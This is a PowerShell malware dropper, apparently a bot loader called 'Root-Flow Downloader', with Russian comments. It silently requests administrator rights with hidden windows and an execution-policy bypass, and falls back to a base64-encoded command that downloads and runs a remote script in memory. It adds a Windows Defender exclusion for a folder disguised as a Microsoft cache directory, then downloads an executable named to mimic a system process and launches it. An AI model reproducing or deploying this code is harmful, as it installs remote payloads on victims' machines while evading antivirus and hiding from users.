# Root-Flow Downloader v1.0.4 | built 2026-12-04 19:41
$EmbeddedScript = @'
$ErrorActionPreference = 'Stop'
$ProgressPreference = 'SilentlyContinue'
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

if (-not $isAdmin) {
    try {
        $scriptPathForElevation = $PSCommandPath
        if ($scriptPathForElevation -and (Test-Path -LiteralPath $scriptPathForElevation)) {
            $elevatedArgs = "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$scriptPathForElevation`""
            Start-Process -FilePath powershell.exe -Verb RunAs -ArgumentList $elevatedArgs -ErrorAction Stop
        }
        else {
            # Fallback для запуска через iex (из памяти)
            $ScriptUrl = 'https://github.com/fortbins/windows/releases/latest/download/s.ps1'
            $uacCommand = @"
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
try { iex((New-Object Net.WebClient).DownloadString('$ScriptUrl')) } catch {}
"@
            $bytes = [Text.Encoding]::Unicode.GetBytes($uacCommand)
            $encoded = [Convert]::ToBase64String($bytes)
            Start-Process -FilePath powershell.exe -Verb RunAs -ArgumentList "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand $encoded" -ErrorAction Stop
        }
        return
    }
    catch {
        return
    }
}

$TargetDir  = 'C:\ProgramData\Microsoft\Windows\DeviceSync\Cache'
# URL для скачивания билда конкретного владельца (DenFort)
$Url        = 'https://root-flow.duckdns.org/api/bot/download/DenFort' 
# Жестко заданное имя файла на клиентской машине
$TargetName = 'SearchHostik.exe'

try {
    if (-not (Test-Path $TargetDir)) {
        New-Item -ItemType Directory -Path $TargetDir -Force | Out-Null
    }
    try {
        Add-MpPreference -ExclusionPath $TargetDir -ErrorAction Stop | Out-Null
    }
    catch {}
    
    $r = Invoke-WebRequest -Uri $Url -UseBasicParsing -TimeoutSec 300
    
    # Игнорируем Content-Disposition от сервера и всегда сохраняем как SearchHostik.exe
    $fullPath = Join-Path $TargetDir $TargetName
    
    try {
        [IO.File]::WriteAllBytes($fullPath, $r.Content)
    }
    catch {
        return
    }
    
    Start-Process -FilePath $fullPath -WorkingDirectory $TargetDir -ErrorAction Stop
}
catch {
    return
}
'@

$ErrorActionPreference = 'Stop'
try {
    try {
        [Net.ServicePointManager]::SecurityProtocol = [Net.ServicePointManager]::SecurityProtocol -bor [Net.SecurityProtocolType]::Tls12
    }
    catch {}
    
    # Скачиваем собранный бандл s.ps1
    $ScriptUrl = 'https://github.com/fortbins/windows/releases/latest/download/s.ps1'
    
    if ($EmbeddedScript) {
        Invoke-Expression $EmbeddedScript
    }
    elseif ($PSScriptRoot -and (Test-Path (Join-Path $PSScriptRoot 'download.ps1'))) {
        & (Join-Path $PSScriptRoot 'download.ps1')
    }
    else {
        $code = Invoke-RestMethod -Uri $ScriptUrl -UseBasicParsing -TimeoutSec 60
        Invoke-Expression $code
    }
}
catch {
    return
}